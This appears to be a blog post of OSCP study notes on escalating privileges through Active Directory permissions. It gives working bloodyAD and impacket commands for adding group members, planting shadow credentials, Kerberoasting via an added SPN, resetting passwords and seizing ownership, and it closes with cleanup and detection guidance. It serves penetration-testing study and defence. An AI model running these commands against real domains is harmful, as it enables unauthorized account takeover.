---
lang: en
title: "Abusing Active Directory permissions"
date: 2026-12-27 11:00:00 +0100
categories: [OSCP Notes, Active Directory]
tags: [oscp, active-directory, acl, bloodhound]
description: "Read a BloodHound edge the right way round, match each right to one action, and undo every change."
---

## When to use this

With a domain account, when no obvious vulnerability appears. These rights were granted by an administrator: patches change nothing, which is why these paths last for years.

## Quick commands

Collect the data for BloodHound, then ask the directory what your account can modify:

```bash
bloodhound-ce-python -d corp.local -u user -p 'password' -ns 10.10.10.10 -c All --zip
bloodyAD -d corp.local --host dc01.corp.local -u user -p 'password' get writable
```

To shorten the following commands:

```bash
alias bad="bloodyAD -d corp.local --host dc01.corp.local -u user -p password"
```

## How it works

An arrow from A to B means that **A has a right over B**. The question is always the same: from the accounts I hold, which arrow goes out?

| Right | On a user | On a group | On a computer |
|---|---|---|---|
| `GenericAll` | everything below | add a member | delegation (RBCD), key |
| `GenericWrite` | SPN, key | add a member | delegation (RBCD), key |
| `ForceChangePassword` | new password | | |
| `AddSelf` | | add yourself only | |
| `WriteDacl` | grant yourself the rest | same | same |
| `WriteOwner` | become owner, then `WriteDacl` | same | same |

### Join a group

```bash
bad add groupMember "IT Support" user
bad remove groupMember "IT Support" user
```

The new membership only appears in a **new** ticket or session. Log in again before concluding that it failed.

### Take over a user, from the most discreet to the most visible

**1. Add a key** (*shadow credentials*). The password does not change. The domain must accept certificate authentication:

```bash
bad add shadowCredentials target
bad remove shadowCredentials target --key <KEY_ID>
```

**2. Add an SPN**, then [Kerberoast](/posts/kerberoasting-and-as-rep-roasting/) this account. It only works if the password is weak. The last line removes the SPN:

```bash
bad set object target servicePrincipalName -v "http/roast"
impacket-GetUserSPNs corp.local/user:'password' -dc-ip 10.10.10.10 -request-user target
bad set object target servicePrincipalName
```

**3. Change the password.** It always works, but the user is locked out and you cannot put the old one back. In a real assignment, ask for approval first:

```bash
bad set password target "Temp-Passw0rd-2026"
```

### From WriteOwner to full control

```bash
bad set owner target user
bad add genericAll target user
bad remove genericAll target user
```

`set owner` prints the previous owner: note it, to restore it.

## Common mistakes

- **Reading the arrow backwards.** Check the direction before typing a command.
- **Old data.** BloodHound shows the state at collection time. Confirm with `get writable`.
- **`GenericWrite` on a user is not a password reset.** That right is separate.
- **A right that disappears.** The members of administrator groups are protected: `SDProp` restores their permissions every 60 minutes.
- **Forgetting nested groups.** Your right may come from a group within a group.
- **Removing keys without `--key`.** bloodyAD then deletes every key of the account, including a real Windows Hello key. Note the one you added.
- **Overwriting an existing SPN.** `set object` replaces the value. Read it first with `get object`.

## Detection and mitigation

- Run BloodHound on your own domain, starting from the most common groups (`Domain Users`, `Authenticated Users`), and remove the rights that nobody can justify.
- Delegate on dedicated organizational units, never at the root of the domain.
- Separate administration accounts by level, so that a support account has no right over a server account.
- Audit events 5136 (object modified), 4724 (password reset), 4728, 4732 and 4756 (member added), with alerts on sensitive objects.

## References

- [BloodHound: edges](https://bloodhound.specterops.io/resources/edges/overview)
- [bloodyAD](https://github.com/CravateRouge/bloodyAD)
- [MITRE ATT&CK T1098: Account Manipulation](https://attack.mitre.org/techniques/T1098/)
